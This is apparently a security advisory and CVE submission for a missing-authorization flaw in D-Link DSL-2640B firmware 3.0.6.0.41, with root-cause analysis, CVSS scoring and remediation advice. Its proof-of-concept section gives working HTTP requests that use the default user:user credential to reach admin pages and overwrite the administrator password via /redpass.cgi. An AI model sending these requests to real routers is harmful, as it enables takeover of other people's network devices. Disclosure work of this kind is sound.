# [CVE-TBD] D-Link DSL-2640B RevA 3.0.6.0.41 Missing Authorization Lets the Default User Account Take Over the Administrator (CWE-862)

## VulDB Submission Fields

- Vendor: D-Link
- Product: DSL-2640B RevA
- Version or Commit: 3.0.6.0.41
- Vulnerability: Missing Authorization (CWE-862)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A missing authorization vulnerability was discovered in D-Link DSL-2640B RevA firmware 3.0.6.0.41. The firmware creates four default accounts at boot (admin/admin, support/support, user/user, nobody/nobody), and the web authorization layer accepts the "user" account for every page without any per-page role check, so a "Normal User" session receives administrative content; worse, /redpass.cgi processes sysPassword (the new administrator password) through cgiConfigPassword, which calls BcmDb_setSysPassword and rewrites the administrator credential without verifying the old password or the caller's role - the old-password check exists only in client-side JavaScript. Reproduction: GET /index.htm with user:user returns 200 and GET /scdmz.html returns 200 as user, then GET /redpass.cgi?sysPassword=userpwn1 with the user credential returns HTTP/1.1 200 Ok; afterwards admin/newpass123 returns 401 and admin/userpwn1 returns 200. Any LAN host that knows the factory user credential therefore takes over the administrator account without any prior device state. Proposed CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The DSL-2640B web interface implements two authorization failures that combine into a full
takeover from the factory `user` account: page-level authorization is absent (the `user` role is
served administrator pages), and the administrator password change handler does not verify the
old password or the caller's role. A `user` session can therefore replace the `admin` password
and log in as administrator.

### Affected Product and Firmware

| Item | Value |
| --- | --- |
| Vendor | D-Link |
| Product | DSL-2640B, hardware revision A |
| Firmware | 3.0.6.0.41 (Windows/Worldwide build) |
| Components | `/bin/cfm` (`cgiConfigPassword` at `0x4797a4`, web authorization layer), `/var/passwd` |
| Endpoints | `/index.htm`, `/scdmz.html`, `/redpass.cgi` |
| Privilege | any authenticated account, including the default `user` |

### Vulnerability Details and Root Cause

At boot `cfm` generates `/var/passwd` with four accounts:

```
admin:<crypt(admin)>      Administrator
support:<crypt(support)>  Technical Support
user:<crypt(user)>        Normal User
nobody:<crypt(nobody)>    nobody for ftp
```

Web behavior observed on the rehosted image:

| Credential | `GET /index.htm` |
| --- | --- |
| `admin:admin` | 200 |
| `support:support` | 401 (web login denied) |
| `user:user` | **200** |

With the `user` session, administrative content is served (`GET /scdmz.html` returns 200, the
DMZ host administration page), showing that the authorization layer
(`CliUtil::checkAuthorization` and the HTTP Basic check) does not apply per-page role
restrictions.

`webs/password.html` builds `redpass.cgi?sysPassword=<new>` and performs the old-password check
only in client-side JavaScript. The server handler `cgiConfigPassword` calls
`BcmDb_setSysPassword`, `setSptPassword` or `setUsrPassword`, then `bcmCreateLoginCfg` and
`BcmPsi_flush`, without verifying a `pwdOld` parameter and without checking the caller's role.

### Vulnerable Component / Function / Call Chain

```
GET /redpass.cgi?sysPassword=<new>        (any authenticated account)
  cfm -> cgiConfigPassword                0x4797a4
    BcmDb_setSysPassword(<new>)           (no old-password check, no role check)
    bcmCreateLoginCfg
    BcmPsi_flush
  -> /var/passwd  admin:<crypt(new)>
```

### Proof of Concept and Reproduction

Administrative content as `user`:

```
GET /index.htm HTTP/1.1
Host: <host>
Authorization: Basic dXNlcjp1c2Vy

GET /scdmz.html HTTP/1.1
Host: <host>
Authorization: Basic dXNlcjp1c2Vy
```

Administrator password replacement as `user` (`poc-request.txt`):

```
GET /redpass.cgi?sysPassword=userpwn1 HTTP/1.1
Host: <host>
Authorization: Basic dXNlcjp1c2Vy
```

`dXNlcjp1c2Vy` is `user:user`. After the request the administrator credential is `admin:userpwn1`.

### Observed Results and Evidence

| Step | Request | Result |
| --- | --- | --- |
| 1 | `admin:admin` -> `/index.htm` | 200 |
| 2 | `support:support` -> `/index.htm` | 401 |
| 3 | `user:user` -> `/index.htm` | 200 |
| 4 | `user:user` -> `/scdmz.html` | 200 (administrator content) |
| 5 | `user:user` -> `/redpass.cgi?sysPassword=userpwn1` | **200 Ok**, `/var/passwd` admin hash becomes `crypt(userpwn1)` |
| 6 | `admin:newpass123` -> `/index.htm` | 401 |
| 7 | `admin:userpwn1` -> `/index.htm` | **200** |

The laboratory administrator password was restored to the factory value after verification.

### Security Impact

Any host on the LAN that knows the documented factory `user` credential obtains administrator
control of the router: WAN configuration, port forwarding, DNS settings, the ISP PPPoE
credentials and the administrator password itself. The support/administrator separation that
the firmware advertises through three distinct accounts is not enforced.

### CWE and CVSS Vector

- CWE-862: Missing Authorization
- CVSS 3.1: `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` = **8.8**

### Related CVEs / Novelty Analysis

- No public CVE was identified for this issue on this firmware at the time of writing.
- A separate issue in the same firmware, an SNTP server command injection in `/sntpcfg.sntp`
  (`BcmSntp_serverRestart`), is a different component with a different root cause; both are
  required for the full attack surface of this image.

### Suggested Remediation

Enforce the role on the server side for every page and every CGI, in particular for
`/scdmz.html` and `/redpass.cgi`. Require the current administrator password for
`cgiConfigPassword` and verify it inside the handler, not in page JavaScript. Ship unique
per-device credentials instead of the static `user`/`support` defaults, or disable those
accounts unless the operator enables them.

### Disclosure Status

- Reported to the vendor: yes.
- Public advisory: pending; the `[CVE-TBD]` placeholder is intentional.
- CVE: requested through the team submission process.
